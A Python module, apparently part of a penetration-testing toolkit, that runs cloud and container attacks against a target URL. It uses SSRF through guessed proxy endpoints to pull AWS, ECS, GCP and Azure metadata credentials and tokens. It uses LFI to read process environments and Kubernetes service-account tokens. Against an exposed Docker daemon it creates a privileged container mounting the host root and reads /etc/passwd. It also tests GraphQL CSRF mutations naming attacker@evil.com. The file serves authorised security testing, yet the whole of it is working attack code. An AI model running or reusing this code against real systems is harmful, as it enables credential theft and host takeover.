#!/usr/bin/env python3
"""
cloud_container.py - Cloud & Container Security Attack Module

Covers:
- AWS IMDSv2 two-step SSRF chain (PUT token → GET credentials)
- ECS task metadata credential exposure
- Lambda environment variable exposure via LFI/SSRF
- Kubernetes API server access via service account token
- Docker daemon API exposure (containers/json, create, exec)
- Container escape indicators (/proc/1/cgroup, CapEff, docker.sock, /proc/mounts)
- GCP metadata server (access token, service account)
- Azure IMDS (subscription, managed identity token)
- GraphQL field-level authorization bypass
- GraphQL subscription abuse
- GraphQL mutation CSRF
- GraphQL persisted query abuse
"""

import requests
import json
import sys
import re
import base64
import time
from urllib.parse import urljoin
from typing import List, Optional, Dict

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "cloud_container", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# AWS IMDSv2 Two-Step SSRF
# ─────────────────────────────────────────────────────────

IMDS_BASE = "http://169.254.169.254"
IMDS_TOKEN_URL   = f"{IMDS_BASE}/latest/api/token"
IMDS_CREDS_URL   = f"{IMDS_BASE}/latest/meta-data/iam/security-credentials/"
IMDS_USERDATA    = f"{IMDS_BASE}/latest/user-data"
IMDS_META        = f"{IMDS_BASE}/latest/meta-data/"
IMDS_IDENTITY    = f"{IMDS_BASE}/latest/dynamic/instance-identity/document"


def test_imdsv2_ssrf(base_url: str, session: requests.Session, ssrf_param: str = "url"):
    """
    Test IMDSv2 SSRF chain:
      Step 1: PUT to /latest/api/token to get IMDSv2 token
      Step 2: GET IAM credentials using that token
    Uses the application as an SSRF proxy.
    """
    print(f"\033[1;35m[*] AWS IMDSv2 SSRF: {base_url}\033[0m")

    # Probe endpoints that might accept a URL parameter (SSRF vector)
    ssrf_paths = [
        "/api/fetch", "/api/proxy", "/proxy", "/fetch",
        "/api/request", "/api/url", "/webhook",
        "/api/webhook", "/api/callback", "/api/redirect",
        "/api/image", "/api/preview",
    ]

    for path in ssrf_paths:
        url = urljoin(base_url, path)

        # Try IMDSv1 first (simpler — just GET)
        for imds_url in [IMDS_META, IMDS_IDENTITY, IMDS_CREDS_URL]:
            for param in [ssrf_param, "url", "target", "redirect", "fetch", "src", "href"]:
                try:
                    r = session.get(url, params={param: imds_url},
                                    verify=False, timeout=8)
                    body = r.text
                    # Echoed request URLs contain "iam/security-credentials",
                    # so require two IMDS fields together and reject HTML.
                    if "<html" in body[:300].lower():
                        continue
                    pairs = (("ami-id", "instance-id"),
                             ("AccessKeyId", "SecretAccessKey"),
                             ('"accountId"', '"region"'))
                    if any(a in body and b in body for a, b in pairs):
                        finding("CRITICAL",
                                f"AWS IMDS accessible via SSRF at {path}?{param}=",
                                f"{url}?{param}={imds_url}",
                                f"IMDSv1 credential/metadata exposed",
                                body[:500])
                except Exception:
                    pass

        # IMDSv2: Need PUT first (harder to chain via SSRF without tool support)
        # Test for IMDSv2 token exposure through the proxy
        for param in ["url", "target", ssrf_param]:
            try:
                # Attempt PUT via SSRF proxy (some proxies forward all methods)
                r = session.request(
                    "PUT",
                    url,
                    params={param: IMDS_TOKEN_URL},
                    headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600",
                             "X-Forwarded-For": "169.254.169.254"},
                    verify=False, timeout=8
                )
                if len(r.text) > 10 and re.match(r'^[A-Za-z0-9+/=]+$', r.text.strip()):
                    finding("HIGH",
                            "Potential IMDSv2 token returned via SSRF proxy",
                            f"{url}?{param}={IMDS_TOKEN_URL}",
                            "IMDSv2 PUT-to-GET token chain may be exploitable",
                            r.text[:100])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# ECS Task Metadata
# ─────────────────────────────────────────────────────────

ECS_META_URL = "http://169.254.170.2/v2/metadata"
ECS_CREDS_URL = "http://169.254.170.2/v2/credentials"

# ECS credentials via environment variable path
ECS_RELATIVE_CREDS = "http://169.254.170.2"


def test_ecs_metadata(base_url: str, session: requests.Session):
    """Test for ECS task metadata credential exposure via SSRF."""
    print(f"\033[1;35m[*] ECS metadata SSRF: {base_url}\033[0m")

    ssrf_paths = ["/api/fetch", "/api/proxy", "/proxy", "/fetch", "/api/url"]
    for path in ssrf_paths:
        url = urljoin(base_url, path)
        for target in [ECS_META_URL, ECS_CREDS_URL]:
            for param in ["url", "target", "src"]:
                try:
                    r = session.get(url, params={param: target},
                                    verify=False, timeout=8)
                    body = r.text
                    if any(x in body for x in [
                        "AccessKeyId", "SecretAccessKey", "RoleArn",
                        "ContainerARN", "TaskARN", "Cluster",
                    ]):
                        finding("CRITICAL",
                                "ECS task metadata/credentials exposed via SSRF",
                                f"{url}?{param}={target}",
                                "IAM role credentials accessible from ECS task",
                                body[:500])
                except Exception:
                    pass


# ─────────────────────────────────────────────────────────
# Lambda Environment Variables
# ─────────────────────────────────────────────────────────

LAMBDA_ENV_PATHS = [
    "/proc/self/environ", "/proc/1/environ",
    "file:///proc/self/environ",
]

LAMBDA_ENV_INDICATORS = [
    "AWS_LAMBDA", "LAMBDA_TASK_ROOT", "AWS_ACCESS_KEY_ID",
    "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN",
    "AWS_EXECUTION_ENV", "_HANDLER",
]


def test_lambda_env_exposure(base_url: str, session: requests.Session):
    """Test for Lambda environment variable exposure via LFI/SSRF."""
    print(f"\033[1;35m[*] Lambda env exposure: {base_url}\033[0m")

    # LFI test via common params
    lfi_paths = [
        "/api/file", "/api/read", "/api/logs",
        "/api/template", "/api/config",
    ]
    lfi_params = ["file", "path", "include", "template", "log", "filename"]

    for path in lfi_paths:
        url = urljoin(base_url, path)
        for param in lfi_params:
            for lfi_target in LAMBDA_ENV_PATHS[:2]:
                try:
                    r = session.get(url, params={param: lfi_target},
                                    verify=False, timeout=8)
                    body = r.text
                    for indicator in LAMBDA_ENV_INDICATORS:
                        if indicator in body:
                            finding("CRITICAL",
                                    f"Lambda env vars exposed via LFI ({param}=)",
                                    f"{url}?{param}={lfi_target}",
                                    f"Lambda indicator: {indicator}",
                                    body[:500])
                            break
                except Exception:
                    pass


# ─────────────────────────────────────────────────────────
# GCP Metadata Server
# ─────────────────────────────────────────────────────────

GCP_META_BASE = "http://metadata.google.internal/computeMetadata/v1"
GCP_TARGETS = {
    "service_account_token": f"{GCP_META_BASE}/instance/service-accounts/default/token",
    "project_id":            f"{GCP_META_BASE}/project/project-id",
    "instance_name":         f"{GCP_META_BASE}/instance/name",
    "ssh_keys":              f"{GCP_META_BASE}/project/attributes/ssh-keys",
}


def test_gcp_metadata(base_url: str, session: requests.Session):
    """Test for GCP metadata server access via SSRF."""
    print(f"\033[1;35m[*] GCP metadata SSRF: {base_url}\033[0m")

    ssrf_params = ["url", "target", "src", "fetch"]
    ssrf_paths = ["/api/fetch", "/proxy", "/api/proxy", "/fetch"]

    for path in ssrf_paths:
        url = urljoin(base_url, path)
        for label, gcp_url in GCP_TARGETS.items():
            for param in ssrf_params:
                try:
                    r = session.get(url,
                                    params={param: gcp_url},
                                    headers={"Metadata-Flavor": "Google"},
                                    verify=False, timeout=8)
                    body = r.text
                    if any(x in body for x in [
                        "access_token", "token_type", "expires_in",
                        "google.internal", "projects/",
                    ]):
                        finding("CRITICAL",
                                f"GCP metadata exposed via SSRF ({label})",
                                f"{url}?{param}={gcp_url}",
                                "GCP service account token or metadata accessible",
                                body[:500])
                except Exception:
                    pass


# ─────────────────────────────────────────────────────────
# Azure IMDS
# ─────────────────────────────────────────────────────────

AZURE_META_BASE = "http://169.254.169.254/metadata"
AZURE_TARGETS = {
    "managed_identity": f"{AZURE_META_BASE}/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    "instance":         f"{AZURE_META_BASE}/instance?api-version=2021-02-01",
    "attested":         f"{AZURE_META_BASE}/attested/document?api-version=2021-02-01",
}


def test_azure_imds(base_url: str, session: requests.Session):
    """Test for Azure IMDS access via SSRF."""
    print(f"\033[1;35m[*] Azure IMDS SSRF: {base_url}\033[0m")

    ssrf_paths = ["/api/fetch", "/proxy", "/api/proxy", "/fetch"]
    ssrf_params = ["url", "target", "src"]

    for path in ssrf_paths:
        url = urljoin(base_url, path)
        for label, azure_url in AZURE_TARGETS.items():
            for param in ssrf_params:
                try:
                    r = session.get(url,
                                    params={param: azure_url},
                                    headers={"Metadata": "true"},
                                    verify=False, timeout=8)
                    body = r.text
                    if any(x in body for x in [
                        "access_token", "subscriptionId", "resourceGroupName",
                        "vmId", "location", "azEnvironment",
                    ]):
                        finding("CRITICAL",
                                f"Azure IMDS exposed via SSRF ({label})",
                                f"{url}?{param}={azure_url}",
                                "Azure managed identity token or instance metadata accessible",
                                body[:500])
                except Exception:
                    pass


# ─────────────────────────────────────────────────────────
# Docker Daemon API
# ─────────────────────────────────────────────────────────

DOCKER_PORTS = [2375, 2376, 4243, 4244]
DOCKER_SOCK  = "/var/run/docker.sock"


def test_docker_daemon(base_url: str, session: requests.Session):
    """Test for exposed Docker daemon API."""
    print(f"\033[1;35m[*] Docker daemon: {base_url}\033[0m")

    from urllib.parse import urlparse
    parsed = urlparse(base_url)
    host = parsed.hostname

    # Test exposed TCP socket
    for port in DOCKER_PORTS:
        docker_base = f"http://{host}:{port}"
        try:
            r = session.get(f"{docker_base}/v1.41/containers/json",
                            verify=False, timeout=5)
            if r.status_code == 200:
                containers = r.json() if r.headers.get("Content-Type", "").startswith("application/json") else []
                finding("CRITICAL",
                        f"Docker daemon exposed on port {port}",
                        f"{docker_base}/v1.41/containers/json",
                        "Unauthenticated access to Docker daemon API",
                        r.text[:500])

                # Try to create a privileged container
                create_url = f"{docker_base}/v1.41/containers/create"
                payload = {
                    "Image": "alpine",
                    "Cmd": ["cat", "/host/etc/passwd"],
                    "Privileged": True,
                    "Binds": ["/:/host:rw"],
                }
                r2 = session.post(create_url, json=payload,
                                  headers={"Content-Type": "application/json"},
                                  verify=False, timeout=8)
                if r2.status_code in [200, 201]:
                    finding("CRITICAL",
                            "Docker daemon: privileged container creation succeeded",
                            create_url,
                            "Full host filesystem access via Docker escape",
                            r2.text[:300])
        except Exception:
            pass

    # Test docker.sock via SSRF/LFI
    docker_sock_ssrf = "unix:///var/run/docker.sock"
    for path in ["/api/docker", "/docker", "/api/proxy"]:
        url = urljoin(base_url, path)
        try:
            r = session.get(url, params={"socket": docker_sock_ssrf},
                            verify=False, timeout=5)
            if "containers" in r.text.lower() or "docker" in r.text.lower():
                finding("CRITICAL",
                        "Docker socket accessible via web endpoint",
                        url, "docker.sock via API proxy", r.text[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Kubernetes API Access
# ─────────────────────────────────────────────────────────

K8S_API_PORTS = [6443, 8443, 8080, 10250, 10255]
K8S_SA_TOKEN_PATH = "/var/run/secrets/kubernetes.io/serviceaccount/token"
K8S_PATHS = [
    "/api/v1/namespaces",
    "/api/v1/secrets",
    "/api/v1/pods",
    "/api/v1/configmaps",
    "/apis/rbac.authorization.k8s.io/v1/clusterroles",
]


def test_kubernetes_api(base_url: str, session: requests.Session):
    """Test for exposed Kubernetes API server and service account token."""
    print(f"\033[1;35m[*] Kubernetes API: {base_url}\033[0m")

    from urllib.parse import urlparse
    parsed = urlparse(base_url)
    host = parsed.hostname

    for port in K8S_API_PORTS[:3]:
        k8s_base = f"https://{host}:{port}"
        for path in K8S_PATHS[:2]:
            try:
                r = session.get(f"{k8s_base}{path}",
                                verify=False, timeout=5)
                if r.status_code == 200:
                    finding("CRITICAL",
                            f"Kubernetes API accessible unauthenticated on port {port}",
                            f"{k8s_base}{path}",
                            "K8s cluster exposed — read secrets, escalate privileges",
                            r.text[:500])
                elif r.status_code == 401:
                    finding("MEDIUM",
                            f"Kubernetes API requires auth on port {port} — test with SA token",
                            f"{k8s_base}{path}",
                            "Obtain service account token from /var/run/secrets/kubernetes.io/serviceaccount/token",
                            "")
            except Exception:
                pass

    # Try to read SA token via LFI
    lfi_paths = ["/api/file", "/api/read", "/api/config", "/api/logs"]
    lfi_params = ["file", "path", "include"]
    for path in lfi_paths:
        url = urljoin(base_url, path)
        for param in lfi_params:
            try:
                r = session.get(url, params={param: K8S_SA_TOKEN_PATH},
                                verify=False, timeout=6)
                # SA tokens are JWTs
                if r.text.count(".") >= 2 and len(r.text) > 100:
                    parts = r.text.strip().split(".")
                    if len(parts) == 3:
                        try:
                            payload = json.loads(
                                base64.b64decode(parts[1] + "==").decode(errors="replace")
                            )
                            if "kubernetes.io" in str(payload):
                                finding("CRITICAL",
                                        "Kubernetes service account token exposed via LFI",
                                        f"{url}?{param}={K8S_SA_TOKEN_PATH}",
                                        "SA token allows K8s API access",
                                        r.text[:300])
                        except Exception:
                            pass
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Container Escape Indicators
# ─────────────────────────────────────────────────────────

ESCAPE_INDICATORS = {
    "/proc/1/cgroup":          "docker",
    "/proc/self/cgroup":       "docker",
    "/.dockerenv":             None,
    "/run/secrets/kubernetes.io/serviceaccount/token": None,
    "/proc/self/mounts":       "docker.sock",
}

CAPEFF_HIGH_VALUE = "0000003fffffffff"  # All caps set (privileged container)


def test_container_escape_indicators(base_url: str, session: requests.Session):
    """Check for container escape via LFI reading container indicator files."""
    print(f"\033[1;35m[*] Container escape indicators: {base_url}\033[0m")

    lfi_params = ["file", "path", "include", "log", "template", "page"]
    lfi_endpoints = [
        "/api/file", "/api/read", "/api/logs",
        "/api/template", "/api/config", "/api/debug",
        "/", "/index",
    ]

    for path in lfi_endpoints:
        url = urljoin(base_url, path)
        for param in lfi_params:
            for indicator_path, keyword in ESCAPE_INDICATORS.items():
                try:
                    r = session.get(url, params={param: indicator_path},
                                    verify=False, timeout=6)
                    body = r.text
                    if keyword and keyword in body:
                        finding("HIGH",
                                f"Container indicator readable: {indicator_path} contains '{keyword}'",
                                f"{url}?{param}={indicator_path}",
                                "May be running inside Docker/container — test for escape",
                                body[:300])
                    elif len(body) > 10 and r.status_code == 200 and ":" in body:
                        # /proc/1/cgroup has cgroup:/ patterns
                        if re.search(r'\d+:\w+:/', body):
                            finding("HIGH",
                                    f"Container cgroup file readable: {indicator_path}",
                                    f"{url}?{param}={indicator_path}",
                                    "Host is containerized; check for privileged flags",
                                    body[:300])

                    # Check /proc/self/status for CapEff
                    if "status" in indicator_path.lower():
                        cap_match = re.search(r'CapEff:\s+([0-9a-f]+)', body)
                        if cap_match:
                            cap_val = cap_match.group(1)
                            if int(cap_val, 16) > int("0000001f", 16):
                                finding("HIGH",
                                        f"High CapEff ({cap_val}) — container may be privileged",
                                        f"{url}?{param}={indicator_path}",
                                        "Privileged container with broad capabilities",
                                        f"CapEff: {cap_val}")
                except Exception:
                    pass


# ─────────────────────────────────────────────────────────
# GraphQL Advanced Attacks
# ─────────────────────────────────────────────────────────

GRAPHQL_PATHS = [
    "/graphql", "/api/graphql", "/gql",
    "/api/gql", "/v1/graphql", "/graphiql",
]


def find_graphql(base_url: str, session: requests.Session) -> Optional[str]:
    for path in GRAPHQL_PATHS:
        url = urljoin(base_url, path)
        try:
            r = session.post(url, json={"query": "{__typename}"},
                             headers={"Content-Type": "application/json"},
                             verify=False, timeout=8)
            if r.status_code == 200 and "__typename" in r.text:
                return url
        except Exception:
            pass
    return None


def test_graphql_field_auth(graphql_url: str, session: requests.Session):
    """Test for field-level authorization bypass in GraphQL."""
    print(f"\033[1;35m[*] GraphQL field-level auth: {graphql_url}\033[0m")

    # Introspect to find sensitive fields
    introspect_q = """
    query { __schema { types { name fields { name type { name } } } } }
    """
    try:
        r = session.post(graphql_url, json={"query": introspect_q},
                         headers={"Content-Type": "application/json"},
                         verify=False, timeout=10)
        if r.status_code != 200:
            return
        schema = r.json().get("data", {}).get("__schema", {})
        types = schema.get("types", [])
    except Exception:
        return

    sensitive_fields = ["password", "secret", "token", "privateKey", "apiKey",
                         "creditCard", "ssn", "salary", "internalNote"]

    for type_def in types:
        type_name = type_def.get("name", "")
        if type_name.startswith("__"):
            continue
        for field in type_def.get("fields") or []:
            field_name = field.get("name", "")
            if any(s.lower() in field_name.lower() for s in sensitive_fields):
                # Try to query this field
                query = f"{{ {type_name[0].lower()}{type_name[1:]} {{ id {field_name} }} }}"
                try:
                    r2 = session.post(graphql_url, json={"query": query},
                                      headers={"Content-Type": "application/json"},
                                      verify=False, timeout=8)
                    data = r2.json().get("data", {})
                    errors = r2.json().get("errors", [])
                    if data and not errors:
                        # Data returned with sensitive field
                        finding("HIGH",
                                f"GraphQL field-level auth bypass: {type_name}.{field_name}",
                                graphql_url,
                                f"Query: {query[:100]}",
                                str(data)[:300])
                except Exception:
                    pass


def test_graphql_subscription_abuse(graphql_url: str, session: requests.Session):
    """Test GraphQL subscription endpoint for unauthorized data access."""
    print(f"\033[1;35m[*] GraphQL subscription abuse: {graphql_url}\033[0m")

    # Many GQL subscription endpoints use WebSocket, but check HTTP polling
    sub_paths = [
        graphql_url.replace("/graphql", "/subscriptions"),
        graphql_url.replace("/graphql", "/ws"),
        graphql_url + "/subscriptions",
    ]

    subscription_query = "subscription { allMessages { id body createdAt } }"
    for url in sub_paths:
        try:
            r = session.post(url, json={"query": subscription_query},
                             headers={"Content-Type": "application/json"},
                             verify=False, timeout=8)
            if r.status_code == 200 and "data" in r.text:
                finding("HIGH",
                        "GraphQL subscription returns data without auth check",
                        url, subscription_query, r.text[:300])
        except Exception:
            pass


def test_graphql_mutation_csrf(base_url: str, session: requests.Session,
                                graphql_url: str):
    """Test GraphQL mutations for CSRF (no CSRF token, GET-based mutations)."""
    print(f"\033[1;35m[*] GraphQL mutation CSRF: {graphql_url}\033[0m")

    # Test: mutation via GET request (bypasses SameSite cookie controls)
    test_mutations = [
        "mutation { deleteAccount(id: 1) { success } }",
        "mutation { updateEmail(email: \"attacker@evil.com\") { success } }",
        "mutation { addAdmin(username: \"hacked\") { id } }",
    ]

    for mutation in test_mutations[:1]:
        try:
            r = session.get(graphql_url,
                            params={"query": mutation},
                            headers={"Origin": "https://evil.com"},
                            verify=False, timeout=8)
            if r.status_code == 200 and "data" in r.text:
                body = r.json()
                if body.get("data") is not None:
                    finding("HIGH",
                            "GraphQL mutation accepted via GET — CSRF possible",
                            graphql_url,
                            f"GET {graphql_url}?query={mutation[:60]}",
                            r.text[:300])
            # Also test: Content-Type: application/x-www-form-urlencoded
            r2 = session.post(graphql_url,
                              data={"query": mutation},
                              headers={"Content-Type": "application/x-www-form-urlencoded",
                                       "Origin": "https://evil.com"},
                              verify=False, timeout=8)
            if r2.status_code == 200 and "data" in r2.text:
                body2 = r2.json()
                if body2.get("data") is not None:
                    finding("HIGH",
                            "GraphQL mutation accepted via form-urlencoded — CSRF vector",
                            graphql_url,
                            "Content-Type: application/x-www-form-urlencoded",
                            r2.text[:300])
        except Exception:
            pass


def test_persisted_query_abuse(graphql_url: str, session: requests.Session):
    """Test GraphQL persisted query abuse (unauthorized cached queries)."""
    print(f"\033[1;35m[*] GraphQL persisted query abuse: {graphql_url}\033[0m")

    # Apollo automatic persisted queries (APQ)
    test_hash = "ecf4edb46e3d4573f1cec0c3b037c86d84bbcdc3dbc50f8f08a2d3af3f4dc2e8"
    apq_payload = {
        "extensions": {
            "persistedQuery": {
                "version": 1,
                "sha256Hash": test_hash,
            }
        }
    }

    try:
        r = session.post(graphql_url,
                         json=apq_payload,
                         headers={"Content-Type": "application/json"},
                         verify=False, timeout=8)
        body = r.text
        if "PersistedQueryNotFound" in body:
            finding("LOW",
                    "GraphQL APQ enabled — test for sensitive cached query enumeration",
                    graphql_url,
                    "Apollo Automatic Persisted Queries enabled",
                    body[:200])
        elif r.status_code == 200 and "data" in body:
            finding("HIGH",
                    "GraphQL persisted query returned data for unknown hash",
                    graphql_url,
                    f"Hash: {test_hash}",
                    body[:300])
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, ssrf_param: str = "url"):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\n\033[1;35m[*] Cloud/Container → {base_url}\033[0m")

        # Cloud metadata SSRF
        test_imdsv2_ssrf(base_url, session, ssrf_param=ssrf_param)
        test_ecs_metadata(base_url, session)
        test_lambda_env_exposure(base_url, session)
        test_gcp_metadata(base_url, session)
        test_azure_imds(base_url, session)

        # Container
        test_docker_daemon(base_url, session)
        test_kubernetes_api(base_url, session)
        test_container_escape_indicators(base_url, session)

        # GraphQL advanced
        gql_url = find_graphql(base_url, session)
        if gql_url:
            print(f"   [+] GraphQL at: {gql_url}")
            test_graphql_field_auth(gql_url, session)
            test_graphql_subscription_abuse(gql_url, session)
            test_graphql_mutation_csrf(base_url, session, gql_url)
            test_persisted_query_abuse(gql_url, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
